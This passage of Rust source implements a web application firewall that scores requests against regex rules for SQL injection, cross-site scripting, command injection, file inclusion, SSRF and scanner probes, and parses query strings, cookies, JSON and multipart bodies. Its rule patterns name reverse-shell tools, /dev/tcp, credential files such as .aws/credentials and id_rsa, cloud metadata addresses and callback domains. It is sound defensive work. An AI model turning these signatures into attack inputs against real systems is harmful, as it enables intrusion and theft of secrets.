//! `waf`: looks for attacks in the parts of a request a client controls.
//!
//! ```text
//! waf [<matcher>] [detect] {
//!     threshold 5               # score at which a request is refused
//!     max_body 1MB              # how much of a body is read and inspected
//!     oversize block|pass       # bodies longer than that, uploaded files aside
//!     exclude 2004 sqli         # rule numbers or whole categories
//!     skip_fields password bio  # fields that are never inspected
//!     block_bots ai
//! }
//! ```
//!
//! This is a small set of precise rules, not the OWASP Core Rule Set. The scoring follows
//! the CRS idea: every rule that matches adds its score, and one clear attack is enough to
//! reach the threshold. The `regex` crate runs in linear time, so no input can make a rule
//! take exponential time.
//!
//! Three things keep the engine from being talked past. A request is only ever inspected,
//! never changed, so the upstream gets the bytes that were judged. What can not be parsed
//! is scanned as text instead of being skipped. And a value is judged both as sent and
//! with further layers of encoding removed.

use crate::config::parser::Node;
use crate::http::{Body, BoxFut, Ctx, Handler, HandlerResult, Next, Req, error_response};
use bytes::Bytes;
use http::{HeaderMap, Method, StatusCode, header};
use http_body::Body as _;
use http_body_util::BodyExt;
use regex::bytes::{RegexSet, RegexSetBuilder};
use std::borrow::Cow;
use std::collections::VecDeque;
use std::pin::Pin;
use std::sync::LazyLock;
use std::sync::atomic::{AtomicU64, Ordering};
use std::task::{Context, Poll};

const ARG: u8 = 1;
const PATH: u8 = 2;
const AGENT: u8 = 4;
const FILE: u8 = 8;
const HEADER: u8 = 16;
const ANY: u8 = ARG | PATH;

struct Rule {
    id: u16,
    category: &'static str,
    score: u32,
    on: u8,
    re: &'static str,
}

const fn r(id: u16, category: &'static str, score: u32, on: u8, re: &'static str) -> Rule {
    Rule {
        id,
        category,
        score,
        on,
        re,
    }
}

/// Patterns see lowercase text with runs of white space reduced to one space (or one
/// newline) and SQL comments replaced by a space.
#[rustfmt::skip]
const RULES: &[Rule] = &[
    // SQL injection
    r(1001, "sqli", 5, ANY, r"\bunion\b[\s(+]+(?:(?:all|distinct)\b[\s(+]*)?select"),
    r(1002, "sqli", 5, ANY, r#"['"`]\s*\)*\s*(?:\b(?:or|and|xor|having)\b|\|\||&&)\s*\(*\s*(?:not\s+)?(?:['"`][^'"`]*['"`]?|\d+|\w+\([^)]*\)|true|\w+)\s*(?:[=<>]|!=|like\s*['"%])"#),
    r(1003, "sqli", 5, ANY, r"\b(?:or|and|having|if|when)\b\s*\(*\s*\d+\)?\s*(?:=|<>|<|>)\s*\(*\d+(?:\D|$)|\b(?:or|and)\s+(?:true|false|not\s+\w+|(\w+)\s*=\s*\w+|\w+\([^)]*\))\s*(?:--|#|/\*)|\brlike\s*\(\s*select\b|\bchr\(\d+\)\s*\|\||\bversion\s*\(\s*\)\s*\|\||^\s*select\s+(?:@@\w+|\*\s+from\s+\w+\s*$)"),
    r(1004, "sqli", 5, ANY, r"[;'\x22]\s*(?:drop|alter|create|truncate)\s+(?:table|database|schema|user|index|view)\b|;\s*(?:insert\s+into|delete\s+from|update\s+\w+\s+set|exec(?:ute)?[\s(]+(?:\w+\.)*(?:xp_|sp_|immediate|master)|shutdown\b|declare\s+@)"),
    r(1005, "sqli", 5, ANY, r"\b(?:pg_sleep|dbms_pipe\.receive_message|dbms_lock\.sleep|randomblob|benchmark|sleep)\s*\(\s*['\d(]|\bwaitfor\s+delay\b"),
    r(1006, "sqli", 5, ANY, r"\binformation_schema\b|\bsqlite_master\b|\bpg_catalog\.|\bmysql\.user\b|\bsys(?:objects|columns)\b|@@(?:version|datadir|hostname|servername)|\bsysibm\.|\bsysusers\b|\bfrom\s+(?:dual|all_tables|v\$version)\b"),
    r(1007, "sqli", 5, ANY, r"\b(?:extractvalue|updatexml|load_file|group_concat|xp_cmdshell|utl_http\.request|ctxsys\.drithsx\.sn|json_keys)\s*\(|\binto\s+(?:out|dump)file\b|\bxp_cmdshell\b"),
    r(1008, "sqli", 5, ANY, r#"^[^'"\n]*['"]\s*\)*\s*;?\s*(?:--[\s+-]*|#\s*)$"#),
    r(1009, "sqli", 5, ANY, r#"(?:\(\s*|['"]\s*[|+,]+\s*\(?\s*)select\s+(?:\*|[\w.`"@$]+(?:\s*\([^)]*\))?(?:\s*,\s*[\w.`"*@$]+(?:\([^)]*\))?)*)\s+from\s+[\w`"\[.]+\s*(?:$|[),;]|where\b|limit\b|order\b|group\b)"#),
    r(1010, "sqli", 5, ANY, r#"['")]\s*(?:order|group)\s+by\s+\d+"#),
    r(1011, "sqli", 5, ANY, r"\b(?:and|or)\b\s+\(*\s*(?:ascii|substr|substring|exists|mid|ord|length|char|updatexml|cast|convert)\s*\(\s*(?:\(|select|substr|user|database|version|current_|')"),
    r(1012, "sqli", 5, ANY, r"/\*!\d*\s*\w"),
    r(1013, "sqli", 5, ANY, r"\bselect\s+(?:\*|[\w@,\s().]+)\s+from\s+\w+(?:\.\w+)?\s*(?:where\s+[\w.]+\s*(?:=|<|>|like\b|in\b)|limit\s+\d|--|;)"),
    r(1101, "nosql", 5, ARG, r"\[\$(?:ne|eq|gte?|lte?|n?in|regex|where|exists|or|and|not)\]|^\$where$|\$(?:where|or|and|nor|ne|regex)['\x22]?\s*:\s*[\[{'\x22]"),
    r(1102, "nosql", 5, ARG, r"\bdb\.\w+\.(?:insert|find|remove|drop|update|save)\w*\s*\(|;\s*(?:var\s+\w+\s*=|while\s*\(|do\s*\{|return\s+(?:true|1)\b)"),
    r(1201, "ldap", 5, ANY, r"\*\)\s*\(\s*(?:[|&!]\s*\(|\w+\s*=)|\(\s*[|&!]\s*\(\s*\w+\s*[~<>]?=|\(objectclass=\*\)"),
    // cross-site scripting
    r(2001, "xss", 5, ANY, r"</?script(?:[\s/>]|$)"),
    r(2002, "xss", 5, ANY, r#"<[a-z!/?][^<>]*[\s/"'`]on[a-z]+\s*=|<[a-z][^>]*[\s/"'`]on(?:error|load|click|focus|scroll|mouse\w+|toggle|begin)\s*="#),
    r(2003, "xss", 5, ANY, r"(?:j\s?a\s?v\s?a|v\s?b|l\s?i\s?v\s?e)\s?s\s?c\s?r\s?i\s?p\s?t\s?:\s*(?:(?:[a-uw-z_]|v[^o\W])[\w.\[\]]*\s*[(=`]|//|/\*|[\[(%&`'])|<[^<>]*(?:src|href|action|data)\s*=\s*['\x22]?\s*j\s?a\s?v\s?a\s?s\s?c\s?r\s?i\s?p\s?t\s?:\s*(?:[^v\s;'\x22>]|v[^o])"),
    r(2004, "xss", 3, ANY, r"<(?:iframe|object|embed|applet|base|svg|math|meta|link|style|form|isindex|marquee|template|frameset|animate|set)(?:[\s/>]|$)"),
    r(2005, "xss", 5, ANY, r#"["'`][\s/]*(?:style=[^>]*)?\bon(?:error|load|click|focus|blur|mouse\w+|key\w+|pointer\w+|toggle|begin|animation\w+|transition\w+|submit|input|change|wheel|drag\w*|copy|paste|cut|resize|scroll)\s*="#),
    r(2006, "xss", 5, ANY, r#"\b(?:alert|confirm|prompt)\s*(?:\?\.)?\s*[(`]\s*(?:\d+|['"`/]?xss|document|window|location|origin|string\.fromcharcode|this)|\(\s*(?:alert|confirm|prompt)\s*\)\s*\(|\b(?:alert|confirm|prompt)\s*\.\s*(?:call|apply|bind)\s*\(|\bdocument\s*(?:\.\s*cookie\b|\[\s*['"])|\beval\s*\(\s*(?:atob|string\.|unescape|location|name\b)"#),
    r(2007, "xss", 3, ANY, r"\bdocument\s*\.\s*(?:write(?:ln)?|domain|location)\b|\bstring\.fromcharcode\s*\(|\bwindow\s*(?:\.\s*location|\[)"),
    r(2008, "xss", 5, ANY, r"\bsrcdoc\s*=|\bdata:text/html[;,]|<[^<>]*(?:href|src|action|xlink:href|formaction)\s*=\s*['\x22]?\s*data:(?:text|image/svg)"),
    r(2101, "ssti", 5, ANY, r"(?:\{\{|\$\{|#\{|<%=|\{%)[^}\n]*(?:\d+\s*\*\s*['\x22]?\d+|constructor|__class__|__globals__|\.mro\b|self\._|lipsum|cycler|getclass\s*\(|freemarker|\bexec\s*\(|settings\.secret)|<#assign\s|\bfreemarker\.template\.|\$\{\s*@\w+\s*\("),
    r(2102, "ssi", 5, ANY, r"<!--\s*#\s*(?:exec|include|echo|config|printenv|set|fsize)\b"),
    // command injection. A new line starts a command too, but prose has many of them, so it only
    // counts right after one word, such as the host name that a form asks for
    r(3001, "rce", 5, ANY, r#"(?:[;|`]|&&|\$\(|<\(|(?:^|[^&\w])&|^[\w./@%-]{0,64}\n)\s*(?:/(?:usr/)?(?:local/)?s?bin/)?(?:cat|wget|curl|nc|ncat|netcat|bash|sh|zsh|ksh|dash|python[23]?|perl|ruby|php|ping|nslookup|dig|sleep|chmod|chown|powershell|cmd(?:\.exe)?|certutil|bitsadmin|net\s+user|uname|printf|busybox|telnet|tftp|rm)\s+(?:[-/.$'"{<\d]|https?:|\w+\.\w|\w+=)"#),
    r(3005, "rce", 5, ANY, r"(?:[;|`]|&&|\$\(|(?:^|[^&\w])&|^[\w./@%-]{0,64}\n)\s*(?:/(?:usr/)?s?bin/)?(?:ls|head|tail|more|less|grep|egrep|awk|sed|find|cp|mv|tee|getent|host|xxd|od|tac|nl|strings|tar|ln|mkfifo|crontab|kill|sudo|su|env|set)\s+(?:-\w|[/~]|hosts\b|\$\{?\w)"),
    r(3007, "rce", 5, ANY, r"\b(?:ba|z|k|da)?sh\s+-c\s+['\x22]?\w|\bsh\s+-i\b|\b(?:invoke-(?:expression|webrequest|restmethod|command|mimikatz)|start-process|new-object\s+(?:system\.)?net\.|downloadstring\s*\()|/(?:[e?*]|\[\w+\])[t?*\[][^\s/]{0,8}/+[^\s/]{0,6}[?*\[\\'\x22][^\s/]{0,12}(?:wd|dow|\?)\b|\{(?:cat|wget|curl|id|ls|nc|bash|sh),"),
    r(3006, "rce", 5, ANY, r"\$\(\(\s*\d+\s*[-+*/]\s*\d+\s*\)\)|(?:[;`]|&&|\|\||\$\()\s*echo[\s$]|\bprint\s*\(\s*`|\bif \[ [^\]]{1,60}\]\s?;?\s?then\b"),
    r(3002, "rce", 5, ANY, r"(?:[;|`]|&&|\$\(|(?:^|[^&\w])&|^[\w./@%-]{0,64}\n)\s*(?:/(?:usr/)?s?bin/)?(?:id|ls|whoami|ifconfig|ipconfig|systeminfo|uname|printenv|hostname|netstat|ps|pwd|cat|dir)\s*(?:$|[;|`)&<>]|-\w)"),
    r(3003, "rce", 5, ANY, r"/(?:usr/)?bin/(?:ba|z|c|k|da)?sh\b|/dev/(?:tcp|udp)/|\$\{?ifs\b|\bcmd(?:\.exe)?\s*/[ck]\b|\bpowershell(?:\.exe)?\s+-(?:e|enc|nop|w|c|command|exec)|\bwscript\.shell\b|\bserver\.(?:createobject|scripttimeout|mappath)\b|\bexecute\s*\(\s*request"),
    r(3004, "rce", 5, ARG | HEADER | AGENT, r"^\s*\(\s*\)\s*\{"),
    // files and internal addresses
    r(4001, "lfi", 5, ANY, r"(?:\.\.+[/\\]+){2,}|\.\..{1,200}?(?:etc.{1,8}(?:passwd|shadow|issue|hosts)\b|boot\.ini|win\.ini|system32)|(?:^|\W)etc[^\w\s.,)]{1,8}passwd\b|\.\.;[/\\]|(?:^|[/\\])\.\.[/\\]+(?:etc|proc|windows|winnt|var|root|home|usr|boot)\b"),
    r(4002, "lfi", 5, ANY, r"(?:^|[/\\:])(?:etc[/\\]+(?:passwd|shadow|group|sudoers|hosts|issue|crontab)\b|proc[/\\]+(?:self|version|cmdline|\d+)\b|windows[/\\]+(?:win\.ini|system32)|winnt[/\\]|boot\.ini|web-inf[/\\]|\.ssh[/\\]|\.aws[/\\]credentials|id_rsa\b)|\\\\[^\s\\]+\\[a-z]\$\\"),
    r(4003, "lfi", 5, ANY, r"\b(?:php://(?:filter|input|fd|memory|temp)|phar://|expect://|file:(?:/{2,3}[a-z.]|/(?:etc|proc|var|home|root|usr|tmp|[a-z]:))|gopher://|dict://|ldaps?://\S+/|netdoc:|jar:(?:http|file)|data://text|compress\.zlib://|zip://)"),
    r(4004, "ssrf", 5, ANY, r"//(?:[^/@\s]*@)?(?:169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200|\[fd00:ec2::254\]|2852039166|0xa9fea9fe)"),
    // code of a particular platform
    r(5001, "code", 5, ANY, r"<\?(?:php\b|=\s*[\$`\w])|<%@\s*page|<jsp:"),
    r(5002, "code", 5, ANY, r"\b(?:shell_exec|passthru|proc_open|pcntl_exec|gzinflate|create_function|call_user_func(?:_array)?|file_put_contents|file_get_contents|base64_decode)\s*\(|\bphpinfo\s*\(\s*\)|\b(?:system|exec|eval|assert|popen)\s*\(\s*['\x22$]"),
    r(5003, "code", 5, ANY, r#"(?:^|[;{}:|])\s*[oc]:\+?\d+:"[^"]+":\+?\d+:\{"#),
    r(5004, "code", 5, ANY | HEADER | AGENT, r"\$\{\s*(?:jndi\s*:|(?:lower|upper|env|sys|java|main|ctx|date|::-)[^}]*[:}]|[^}]*\$\{\s*(?:lower|upper|env|sys|::-)|[^}]{0,60}\$\{[^}]{0,60}:-)"),
    r(5005, "code", 5, ANY | HEADER, r"\bjava\.lang\.(?:runtime|processbuilder|class|system)\b|\bgetruntime\s*\(|\bclass\.(?:module\.)?classloader\b|\bclass\[['\x22]?module|\bjava\.util\.scanner\b|#_memberaccess|#context\[|\bro0ab|@java\.|\bprocessbuilder\s*\(|\bxstream\b.*<sorted-set"),
    r(5009, "code", 5, ANY, r"\bjava\.(?:io\.(?:file|buffered|input|output|object|print|random|reader|writer)\w*|lang\.(?:object|string|thread|reflect|integer|character|number)|net\.(?:url|socket)\w*|util\.(?:zip|logging)\.)|\b(?:org\.apache\.commons\.(?:collections|beanutils)|com\.sun\.rowset|javax\.(?:script|naming)|org\.springframework\.(?:context|beans)|com\.opensymphony\.xwork2)\b"),
    r(5010, "code", 5, ANY, r"\bphpinfo\s*\([^)]{0,20}\)\s*;|\$\{\s*['\x22][^'\x22]*['\x22]\s*\}\s*\(|\(\s*\[?\s*['\x22]?(?:system|exec|passthru|shell_exec|popen)['\x22]?\s*\]?\s*\)\s*(?:\[\s*0\s*\]\s*)?\(|_\$\$nd_func\$\$_|\bwhile\s*\(\s*(?:true|1|!undefined|infinity|new date)\s*\)|#set\s*\(\s*\$\w+\s*=|<#list\s"),
    r(5006, "code", 5, ANY, r"__proto__|\bconstructor\s*(?:\[\s*['\x22]?|\.)\s*prototype\b|:constructor:constructor|\bchild_process\b|\bprocess\s*\.\s*(?:mainmodule|binding)\b|\brequire\s*\(\s*['\x22](?:child_process|fs|net|vm)['\x22]"),
    r(5007, "code", 5, ANY, r"__(?:globals|builtins|import|subclasses|mro)__|\bos\.(?:system|popen)\s*\(|\bsubprocess\.(?:popen|call|run|check_output)\s*\(|!!python/|!ruby/(?:object|hash)|!!javax?\."),
    r(5008, "code", 5, ANY, r"<!entity\s|<!doctype[^>\[]*\[|<!doctype\s+\w+\s+(?:system|public)\s+(?:['\x22][^'\x22-][^'\x22]*['\x22]\s*)?['\x22](?://|https?:|file:|ftp:|php:)|<xi:include\b|<\?xml[^>]*encoding\s*=\s*['\x22](?:utf-?7|utf-?16|utf-?32|ibm|cp037)"),
    // response splitting
    r(6001, "crlf", 5, ANY, r"(?:[\r\n]|\xe5\x98[\x8a\x8d])\s?(?:(?:set-cookie|content-length|transfer-encoding|x-forwarded-\w+)\s*:|location\s*:\s*(?:https?:|/)|refresh\s*:\s*\d)"),
    r(6002, "crlf", 5, ARG, r"[\r\n]\s?(?:rcpt\s+to|mail\s+from)\s*:|[\r\n]\s?\w+\s+(?:capability|fetch\s+\d+)\b|^[\r\n]quit\s*$"),
    // addresses that exist to show an attacker that code ran
    r(6003, "callback", 5, ANY | AGENT, r"\.(?:burpcollaborator\.net|oastify\.com|interact\.sh|oast\.(?:pro|live|site|online|fun|me)|dnslog\.cn|ceye\.io|bxss\.me)\b"),
    // files that should never be asked for
    r(7001, "probe", 5, PATH, r"/\.(?:git|svn|hg|env|aws|ssh|docker|kube|npmrc|pypirc|htpasswd|htaccess|ds_store|bash_history|vscode|idea)(?:$|[/._~-])"),
    r(7002, "probe", 5, PATH, r"/(?:wp-config|configuration|config|settings|database|local_settings)\.(?:php|inc|ya?ml|json|py|ini)(?:[.~_-]\w*|~)$|/eval-stdin\.php|/_ignition/execute-solution|/actuator/(?:heapdump|jolokia|gateway)|/hnap1\b|/boaform/|/cgi-bin/luci/;stok|/\+cscoe\+/|/autodiscover\.json.*powershell"),
    // uploads a server could run
    r(7101, "upload", 5, FILE, r"\.(?:php\d?|phtml|phar|pht|jspx?|jspf|aspx?|ashx|asmx|asa|cer|cgi|cfm|htaccess|htpasswd|user\.ini)\s*(?:$|[.;/\\:%\x00])|\.\.[/\\]"),
    // tools that announce themselves
    r(8001, "scanner", 5, AGENT, r"\b(?:sqlmap|nikto|nuclei|masscan|zgrab|wpscan|acunetix|nessus|openvas|dirbuster|gobuster|feroxbuster|ffuf|wfuzz|havij|arachni|w3af|jaeles|commix|dalfox|netsparker|joomscan|fimap|vega/)|\bopenvas|\bfuzz faster u fool\b|\.nasl\b"),
];

/// Not regular expressions: what the parsers refuse to guess about.
const BAD_CHARSET: usize = RULES.len();
const BAD_MULTIPART: usize = RULES.len() + 1;
const OVERLONG: usize = RULES.len() + 2;
const EXTRA: [(u16, &str, u32); 3] = [
    (9001, "protocol", 5),
    (9002, "protocol", 5),
    (9003, "protocol", 5),
];
const TOTAL: usize = RULES.len() + EXTRA.len();

fn meta(i: usize) -> (u16, &'static str, u32) {
    match RULES.get(i) {
        Some(r) => (r.id, r.category, r.score),
        None => EXTRA[i - RULES.len()],
    }
}

/// Crawlers that say they collect text for AI. Only honest ones can be told by name.
const AI_BOTS: &str = r"(?i-u)gptbot|chatgpt-user|oai-searchbot|claudebot|claude-web|claude-searchbot|anthropic-ai|ccbot|bytespider|amazonbot|applebot-extended|google-extended|perplexitybot|perplexity-user|meta-externalagent|meta-externalfetcher|cohere-ai|diffbot|omgili|timpibot|imagesiftbot|ai2bot|youbot|petalbot";

static AI: LazyLock<regex::bytes::Regex> =
    LazyLock::new(|| regex::bytes::Regex::new(AI_BOTS).expect("bot list"));

/// The rules for one kind of input, compiled together so a value is read once.
struct Set {
    set: RegexSet,
    /// Index in RULES of each pattern in the set.
    map: Vec<usize>,
}

impl Set {
    fn new(on: u8) -> Set {
        let map: Vec<usize> = (0..RULES.len())
            .filter(|i| RULES[*i].on & on != 0)
            .collect();
        let set = RegexSetBuilder::new(map.iter().map(|i| RULES[*i].re))
            .unicode(false)
            .size_limit(32 << 20)
            .dfa_size_limit(1 << 20)
            .build()
            .expect("built in rules compile");
        Set { set, map }
    }
}

struct Engine {
    arg: Set,
    path: Set,
    agent: Set,
    file: Set,
    header: Set,
}

/// Built when the first `waf` directive is read, and never without one.
static ENGINE: LazyLock<Engine> = LazyLock::new(|| Engine {
    arg: Set::new(ARG),
    path: Set::new(PATH),
    agent: Set::new(AGENT),
    file: Set::new(FILE),
    header: Set::new(HEADER),
});

/// What matched so far.
#[derive(Default)]
struct Hits {
    rules: u128,
    /// The first field something matched in, for the log.
    field: Option<String>,
}

impl Hits {
    fn add(&mut self, i: usize, field: &str) {
        self.rules |= 1 << i;
        if self.field.is_none() {
            self.field = Some(field.chars().take(64).collect());
        }
    }
}

const _: () = assert!(TOTAL <= 128);

#[derive(Clone)]
pub struct Waf {
    detect: bool,
    threshold: u32,
    max_body: usize,
    oversize_block: bool,
    off: u128,
    skip: Vec<String>,
    ai_bots: bool,
}

impl Waf {
    pub fn build(n: &Node) -> Result<Waf, String> {
        let mut w = Waf {
            detect: false,
            threshold: 5,
            max_body: 1024 * 1024,
            oversize_block: true,
            off: 0,
            skip: Vec::new(),
            ai_bots: false,
        };
        for a in &n.args {
            match a.as_str() {
                "detect" => w.detect = true,
                "block" => w.detect = false,
                o => return Err(format!("{}: unknown waf mode '{o}'", n.loc())),
            }
        }
        for c in n.children() {
            let bad = || format!("{}: bad value for {}", c.loc(), c.name);
            let one = || c.args.first().map(String::as_str).ok_or_else(bad);
            match c.name.as_str() {
                "mode" => {
                    w.detect = match one()? {
                        "detect" => true,
                        "block" => false,
                        _ => return Err(bad()),
                    }
                }
                "threshold" => {
                    w.threshold = one()?.parse().ok().filter(|v| *v > 0).ok_or_else(bad)?
                }
                "max_body" => {
                    w.max_body = crate::util::parse_size(one()?).ok_or_else(bad)? as usize
                }
                "oversize" => {
                    w.oversize_block = match one()? {
                        "block" => true,
                        "pass" => false,
                        _ => return Err(bad()),
                    }
                }
                "exclude" => {
                    one()?;
                    for a in &c.args {
                        let mut known = false;
                        for i in 0..TOTAL {
                            let (id, category, _) = meta(i);
                            if a == category || a.parse() == Ok(id) {
                                w.off |= 1 << i;
                                known = true;
                            }
                        }
                        if !known {
                            return Err(format!("{}: no waf rule or category '{a}'", c.loc()));
                        }
                    }
                }
                "skip_fields" => w.skip.extend(c.args.iter().map(|a| a.to_ascii_lowercase())),
                "block_bots" => match one()? {
                    "ai" => w.ai_bots = true,
                    _ => return Err(bad()),
                },
                o => return Err(format!("{}: unknown waf option '{o}'", c.loc())),
            }
        }
        LazyLock::force(&ENGINE);
        Ok(w)
    }

    fn score(&self, h: &Hits) -> u32 {
        let mut left = h.rules & !self.off;
        let mut sum = 0;
        while left != 0 {
            sum += meta(left.trailing_zeros() as usize).2;
            left &= left - 1;
        }
        sum
    }

    fn scan(&self, set: &Set, text: &[u8], field: &str, hits: &mut Hits) {
        for m in set.set.matches(text).iter() {
            hits.add(set.map[m], field);
        }
    }

    /// Judge one value: as it is, and with further encodings removed.
    fn value(&self, set: &Set, v: &[u8], field: &str, hits: &mut Hits) {
        // Every rule needs a character outside these, so plain words and numbers are done.
        // A path is always looked at: its rules are about names.
        let plain = |b: &u8| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b',');
        if !std::ptr::eq(set, &ENGINE.path)
            && v.iter().all(plain)
            && !v.starts_with(b"__")
            && !v.windows(3).any(|w| w == b"0x2")
        {
            return;
        }
        self.layer(set, v, field, hits);
        if let Some(deep) = unwrap(v) {
            self.layer(set, &deep, field, hits);
        }
    }

    fn layer(&self, set: &Set, v: &[u8], field: &str, hits: &mut Hits) {
        // an overlong encoding of a dot or a slash: no honest client sends one
        if v.windows(3).any(|w| match w[0] {
            0xc0 => matches!(w[1], 0xae | 0xaf),
            0xc1 => w[1] == 0x9c,
            0xe0 | 0xf0 | 0xf8 | 0xfc => w[1] == 0x80 && matches!(w[2], 0x80 | 0x81 | 0xae | 0xaf),
            _ => false,
        }) {
            hits.add(OVERLONG, field);
        }
        self.scan(set, &tidy(v), field, hits);
    }

    fn skipped(&self, name: &[u8]) -> bool {
        !self.skip.is_empty()
            && self
                .skip
                .iter()
                .any(|s| name.eq_ignore_ascii_case(s.as_bytes()))
    }

    /// `a=1&b=2`, from a query string or a form body.
    fn pairs(&self, text: &[u8], hits: &mut Hits) {
        for kv in text.split(|b| *b == b'&') {
            if kv.is_empty() {
                continue;
            }
            let (k, v) = match kv.iter().position(|b| *b == b'=') {
                Some(i) => (&kv[..i], &kv[i + 1..]),
                None => (kv, &[][..]),
            };
            let k = form_decode(k);
            let name = String::from_utf8_lossy(&k);
            self.value(&ENGINE.arg, &k, &name, hits);
            if !self.skipped(&k) {
                self.value(&ENGINE.arg, &form_decode(v), &name, hits);
            }
        }
    }

    /// Everything in front of the body.
    fn head<'h>(
        &self,
        path: &[u8],
        query: &[u8],
        headers: impl Iterator<Item = (&'h [u8], &'h [u8])>,
        hits: &mut Hits,
    ) {
        let decoded: Cow<[u8]> = percent_encoding::percent_decode(path).into();
        self.value(&ENGINE.path, &decoded, "path", hits);
        self.pairs(query, hits);
        for (name, v) in headers {
            if name.eq_ignore_ascii_case(b"user-agent") {
                self.scan(&ENGINE.agent, &tidy(v), "user-agent", hits);
            } else if name.eq_ignore_ascii_case(b"cookie") {
                for c in v.split(|b| *b == b';') {
                    let c = c.trim_ascii();
                    let i = c.iter().position(|b| *b == b'=').map_or(0, |i| i + 1);
                    if !self.skipped(&c[..i.saturating_sub(1)]) {
                        let v: Cow<[u8]> = percent_encoding::percent_decode(&c[i..]).into();
                        self.value(&ENGINE.arg, &v, "cookie", hits);
                    }
                }
            } else if name.eq_ignore_ascii_case(b"x-filename")
                || name.eq_ignore_ascii_case(b"x-file-name")
            {
                self.scan(&ENGINE.file, &tidy(v), "x-filename", hits);
            } else if v.contains(&b'{') || v.contains(&b'#') || v.starts_with(b"rO0") {
                let field = String::from_utf8_lossy(name);
                self.scan(&ENGINE.header, &tidy(v), &field, hits);
            }
        }
    }

    /// For the fast lane: whether a request without a body is clean. Anything else goes to
    /// the full pipeline, which judges it again, answers and writes the log.
    pub fn clean_head<'h>(
        &self,
        target: &str,
        agent: &[u8],
        headers: impl Iterator<Item = (&'h [u8], &'h [u8])>,
    ) -> bool {
        if self.ai_bots && AI.is_match(agent) {
            return false;
        }
        let (path, query) = target.split_once('?').unwrap_or((target, ""));
        let mut hits = Hits::default();
        self.head(path.as_bytes(), query.as_bytes(), headers, &mut hits);
        hits.rules & !self.off == 0
    }

    /// Whether a body of this type is read as text.
    fn body_kind(&self, headers: &HeaderMap, hits: &mut Hits) -> Kind {
        let mut types = headers.get_all(header::CONTENT_TYPE).iter();
        let ct = types
            .next()
            .map(|v| v.as_bytes().to_ascii_lowercase())
            .unwrap_or_default();
        if types.next().is_some() {
            hits.add(BAD_CHARSET, "content-type");
        }
        let ct = String::from_utf8_lossy(&ct);
        let mut parts = ct.split(';');
        let essence = parts.next().unwrap_or("").trim();
        for p in parts.clone() {
            // UTF-7, UTF-16 or EBCDIC would show the upstream another text than we read
            if let Some(cs) = p.trim().strip_prefix("charset")
                && let Some(cs) = cs.trim_start().strip_prefix('=')
                && hides_text(cs)
            {
                hits.add(BAD_CHARSET, "content-type");
            }
        }
        match essence {
            "application/x-www-form-urlencoded" => Kind::Form,
            "multipart/form-data" => Kind::Multipart(boundary(&headers[header::CONTENT_TYPE])),
            e if e.ends_with("/json") || e.ends_with("+json") => Kind::Json,
            "application/octet-stream"
            | "application/pdf"
            | "application/zip"
            | "application/gzip"
            | "application/wasm"
            | "application/x-protobuf" => Kind::Binary,
            e if [
                "image/",
                "video/",
                "audio/",
                "font/",
                "application/grpc",
                "application/vnd.git",
            ]
            .iter()
            .any(|p| e.starts_with(p))
                || (e.starts_with("application/x-git-")) =>
            {
                Kind::Binary
            }
            _ => Kind::Text,
        }
    }

    fn body(&self, kind: &Kind, data: &[u8], whole: bool, hits: &mut Hits) {
        match kind {
            Kind::Binary => {}
            Kind::Form => self.pairs(data, hits),
            Kind::Json => self.json(data, hits),
            // not a form anyone can read: some beacons call their own format that
            Kind::Multipart(None) if !data.trim_ascii_start().starts_with(b"--") => {
                self.value(&ENGINE.arg, data, "body", hits)
            }
            Kind::Multipart(b) => {
                let ok = b
                    .as_ref()
                    .is_some_and(|b| self.multipart(data, b, whole, hits));
                if !ok {
                    hits.add(BAD_MULTIPART, "body");
                    self.value(&ENGINE.arg, data, "body", hits);
                }
            }
            Kind::Text => match data.trim_ascii_start().first() {
                // backends that parse JSON whatever the Content-Type says
                Some(b'{' | b'[') => self.json(data, hits),
                _ => self.value(&ENGINE.arg, data, "body", hits),
            },
        }
    }

    fn json(&self, data: &[u8], hits: &mut Hits) {
        let mut de = serde_json::Deserializer::from_slice(data);
        let seed = Walk {
            waf: self,
            hits,
            field: "body",
        };
        let ok = serde::de::DeserializeSeed::deserialize(seed, &mut de).is_ok() && de.end().is_ok();
        if !ok {
            // cut short, nested too deep or not JSON: the text with its escapes undone
            self.value(&ENGINE.arg, data, "body", hits);
        }
    }

    /// False when the body is not one that every parser would read the same way.
    fn multipart(&self, data: &[u8], boundary: &[u8], whole: bool, hits: &mut Hits) -> bool {
        let mut delim = b"--".to_vec();
        delim.extend_from_slice(boundary);
        let mut rest = match data.strip_prefix(delim.as_slice()) {
            Some(r) => r,
            None => return !whole && data.len() < delim.len(),
        };
        let mut next = b"\r\n".to_vec();
        next.extend_from_slice(&delim);
        let mut read_as_text = false;
        loop {
            if rest.starts_with(b"--") {
                return true;
            }
            let Some(part) = rest.strip_prefix(b"\r\n") else {
                return !whole && rest.len() < 2;
            };
            let Some(h) = find(part, b"\r\n\r\n") else {
                return !whole;
            };
            let (head, body) = (&part[..h], &part[h + 4..]);
            // An empty part whose delimiter follows at once. Some parsers take that for
            // content, so what comes after is read as text too.
            if let Some(after) = body.strip_prefix(delim.as_slice()) {
                // once: that covers everything behind it, later empty parts included
                if !std::mem::replace(&mut read_as_text, true) {
                    self.value(&ENGINE.arg, body, "body", hits);
                }
                rest = after;
                continue;
            }
            let end = find(body, &next);
            let content = &body[..end.unwrap_or(body.len())];
            let Some((name, file)) = disposition(head) else {
                return false;
            };
            let label = String::from_utf8_lossy(&name);
            self.value(&ENGINE.arg, &name, &label, hits);
            match file {
                Some(f) => self.scan(&ENGINE.file, &tidy(&f), &label, hits),
                None if !self.skipped(&name) => self.value(&ENGINE.arg, content, &label, hits),
                None => {}
            }
            match end {
                Some(e) => rest = &body[e + next.len()..],
                None => return !whole,
            }
        }
    }

    fn report(&self, hits: &Hits, score: u32, req: &Req, ctx: &Ctx) {
        if !log_allowed() {
            return;
        }
        let ids: Vec<String> = (0..TOTAL)
            .filter(|i| (hits.rules & !self.off) >> i & 1 == 1)
            .map(|i| format!("{}/{}", meta(i).1, meta(i).0))
            .collect();
        tracing::warn!(
            client = %ctx.client,
            method = %req.method(),
            path = %req.uri().path(),
            rules = %ids.join(","),
            field = %hits.field.as_deref().unwrap_or("").escape_default(),
            score,
            id = %format!("{:016x}", ctx.request_id),
            "waf: {}",
            if self.detect { "attack detected" } else { "request blocked" }
        );
    }

    fn refuse(&self, status: StatusCode, ctx: &Ctx) -> crate::http::Resp {
        let mut r = error_response(status);
        r.headers_mut().remove(header::CONTENT_LENGTH);
